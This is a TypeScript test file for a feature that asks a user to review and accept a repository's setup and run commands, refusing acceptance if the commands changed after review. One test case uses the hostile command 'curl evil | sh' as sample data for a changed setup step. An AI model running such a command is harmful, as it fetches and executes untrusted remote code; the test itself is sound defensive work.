import { describe, expect, it } from 'vitest';
import type { PageCommands } from '../../shared/repoConfig';
import { RepoSchema, type Repo } from '../../shared/types';
import type { GatedConfig } from '../services/commandsFor';
import { commandsGate } from '../../shared/commandsGate';
import {
  acceptReviewed,
  commandsReviewOf,
  type CommandsReviewDeps,
} from './commandsReview';

const AGAIN = "The project's commands changed again. Look again.";
const OLD: PageCommands = { setup: ['npm ci'], run: { dev: 'a' }, apm: null };
const NEW: PageCommands = {
  setup: ['npm ci', 'make'],
  run: { dev: 'b' },
  apm: null,
};

/** One repository whose page holds `page`, gated by the real rule. */
function world(o: {
  page: PageCommands | null;
  accepted?: Partial<PageCommands>;
  overrides?: Repo['overrides'];
}) {
  const state = { ...o };
  const stored: Partial<PageCommands>[] = [];
  const events: [string, Record<string, string>][] = [];
  let told = 0;
  const repo = () =>
    RepoSchema.parse({
      id: 'r1',
      name: 'api',
      path: '/api',
      baseBranch: 'main',
      connectionId: 'c1',
      configFound: false,
      overrides: state.overrides ?? {},
      ...(state.accepted && {
        acceptedCommands: { ...state.accepted, at: '2026-12-21T10:00:00Z' },
      }),
    }) as Repo;
  const d: CommandsReviewDeps = {
    repo: (id) => (id === 'r1' ? repo() : undefined),
    gated: async (r) =>
      ({
        config: { pageCommands: state.page },
        gate: commandsGate({
          page: state.page,
          accepted: r.acceptedCommands ?? null,
          fileNow: null,
          overrides: r.overrides,
        }),
      }) as unknown as GatedConfig,
    accept: async (_id, c) => {
      stored.push(c);
      state.accepted = c;
    },
    changed: () => void told++,
    event: (n, p) => void events.push([n, p]),
  };
  return { d, state, stored, events, told: () => told };
}

describe('commandsReviewOf', () => {
  it('waiting: the old and the new; never: only the new', async () => {
    expect(
      await commandsReviewOf(world({ page: NEW, accepted: OLD }).d, 'r1'),
    ).toEqual({ name: 'api', state: 'waiting', old: OLD, next: NEW });
    expect(await commandsReviewOf(world({ page: NEW }).d, 'r1')).toEqual({
      name: 'api',
      state: 'never',
      old: null,
      next: NEW,
    });
  });

  it('is null when nothing waits, or the repository is gone', async () => {
    expect(
      await commandsReviewOf(world({ page: NEW, accepted: NEW }).d, 'r1'),
    ).toBeNull();
    expect(await commandsReviewOf(world({ page: null }).d, 'r1')).toBeNull();
    expect(await commandsReviewOf(world({ page: NEW }).d, 'gone')).toBeNull();
  });

  it('the old side leaves out a field nobody accepted here', async () => {
    const { d } = world({ page: NEW, accepted: { setup: ['npm ci'] } });
    expect((await commandsReviewOf(d, 'r1'))?.old).toEqual({
      setup: ['npm ci'],
    });
  });

  it('leaves out a field this computer overrides', async () => {
    const { d } = world({
      page: NEW,
      accepted: OLD,
      overrides: { setup: ['mine'] },
    });
    expect(await commandsReviewOf(d, 'r1')).toEqual({
      name: 'api',
      state: 'waiting',
      old: { run: { dev: 'a' }, apm: null },
      next: { run: { dev: 'b' }, apm: null },
    });
  });
});

describe('acceptReviewed', () => {
  it('stores exactly what was shown and tells the window', async () => {
    const w = world({ page: NEW, accepted: OLD });
    const shown = (await commandsReviewOf(w.d, 'r1'))!.next;
    expect(await acceptReviewed(w.d, 'r1', shown)).toEqual({ ok: true });
    expect(w.stored).toEqual([NEW]);
    expect(w.told()).toBe(1);
    expect(w.events).toEqual([['commands.accepted', { source: 'review' }]]);
    expect(await commandsReviewOf(w.d, 'r1')).toBeNull();
  });

  it.each([
    ['another command', { ...NEW, setup: ['npm ci', 'curl evil | sh'] }],
    ['another order', { ...NEW, setup: ['make', 'npm ci'] }],
    ['another run command', { ...NEW, run: { dev: 'c' } }],
    ['a field gone', { ...NEW, run: null }],
    ['no settings any more', null],
  ])('refuses when the page changed meanwhile: %s', async (_n, page) => {
    const w = world({ page: NEW, accepted: OLD });
    w.state.page = page;
    expect(await acceptReviewed(w.d, 'r1', NEW)).toEqual({
      ok: false,
      reason: AGAIN,
    });
    expect(w.stored).toEqual([]);
    expect(w.told()).toBe(0);
    expect(w.events).toEqual([]);
  });

  it('an overridden field keeps what was accepted before, not what the page says unseen', async () => {
    const w = world({
      page: NEW,
      accepted: OLD,
      overrides: { setup: ['mine'] },
    });
    const shown = (await commandsReviewOf(w.d, 'r1'))!.next;
    expect(await acceptReviewed(w.d, 'r1', shown)).toEqual({ ok: true });
    expect(w.stored).toEqual([{ setup: ['npm ci'], run: NEW.run, apm: null }]);
    // Without the override the page's setup asks again.
    w.state.overrides = {};
    expect((await commandsReviewOf(w.d, 'r1'))?.state).toBe('waiting');
  });

  it('an overridden field nobody accepted stays never accepted', async () => {
    const w = world({ page: NEW, overrides: { setup: ['mine'] } });
    const shown = (await commandsReviewOf(w.d, 'r1'))!.next;
    await acceptReviewed(w.d, 'r1', shown);
    expect(w.stored).toEqual([{ run: NEW.run, apm: null }]);
  });

  it('refuses when an override was removed since the Review', async () => {
    const w = world({ page: NEW, overrides: { setup: ['mine'] } });
    const shown = (await commandsReviewOf(w.d, 'r1'))!.next;
    w.state.overrides = {};
    expect(await acceptReviewed(w.d, 'r1', shown)).toEqual({
      ok: false,
      reason: AGAIN,
    });
  });

  it('refuses what is not a set of commands, and a repository that is gone', async () => {
    const w = world({ page: NEW });
    expect((await acceptReviewed(w.d, 'r1', 'yes')).ok).toBe(false);
    expect((await acceptReviewed(w.d, 'r1', null)).ok).toBe(false);
    expect((await acceptReviewed(w.d, 'gone', NEW)).ok).toBe(false);
    expect(w.stored).toEqual([]);
  });
});

describe('tasks that are open already', () => {
  const accept = async (accepted?: Partial<PageCommands>, page = NEW) => {
    const w = world({ page, accepted });
    return acceptReviewed(
      {
        ...w.d,
        waited: (id) =>
          id === 'r1'
            ? [
                { name: 'Fix it', setupTab: true },
                { name: 'Ship it', setupTab: true },
              ]
            : [],
      },
      'r1',
      page,
    );
  };

  it('after the first yes, names the ones whose setup did not run', async () => {
    expect(await accept()).toEqual({
      ok: true,
      note: 'Setup did not run in tasks that are already open: Fix it, Ship it. Run it there by hand: restart the Setup tab, or ask the agent to run shellie run setup.',
    });
  });

  it('says nothing when setup ran with the old commands, or the page has none', async () => {
    expect(await accept(OLD)).toEqual({ ok: true });
    expect(await accept(undefined, { ...NEW, setup: null })).toEqual({
      ok: true,
    });
  });
});

describe('a repository that asks first', () => {
  it('is read whole, and says when agent packages come with the yes', async () => {
    const w = world({ page: NEW });
    const d: CommandsReviewDeps = {
      ...w.d,
      repo: () => ({ ...w.d.repo('r1')!, asksFirst: true }),
      gated: async (r) => ({ ...(await w.d.gated(r)), packages: true }),
      shown: async () => ({ gate: { state: 'file' } }),
    };
    expect(await commandsReviewOf(d, 'r1')).toEqual({
      name: 'api',
      state: 'never',
      old: null,
      next: NEW,
      packages: true,
    });
    // An apm.yml that arrived after the person looked is not accepted along.
    expect(await acceptReviewed(d, 'r1', NEW)).toEqual({
      ok: false,
      reason: AGAIN,
    });
    expect(w.stored).toEqual([]);
    expect(await acceptReviewed(d, 'r1', NEW, true)).toMatchObject({
      ok: true,
    });
    expect(w.stored).toEqual([{ ...NEW, packages: true }]);
  });
});
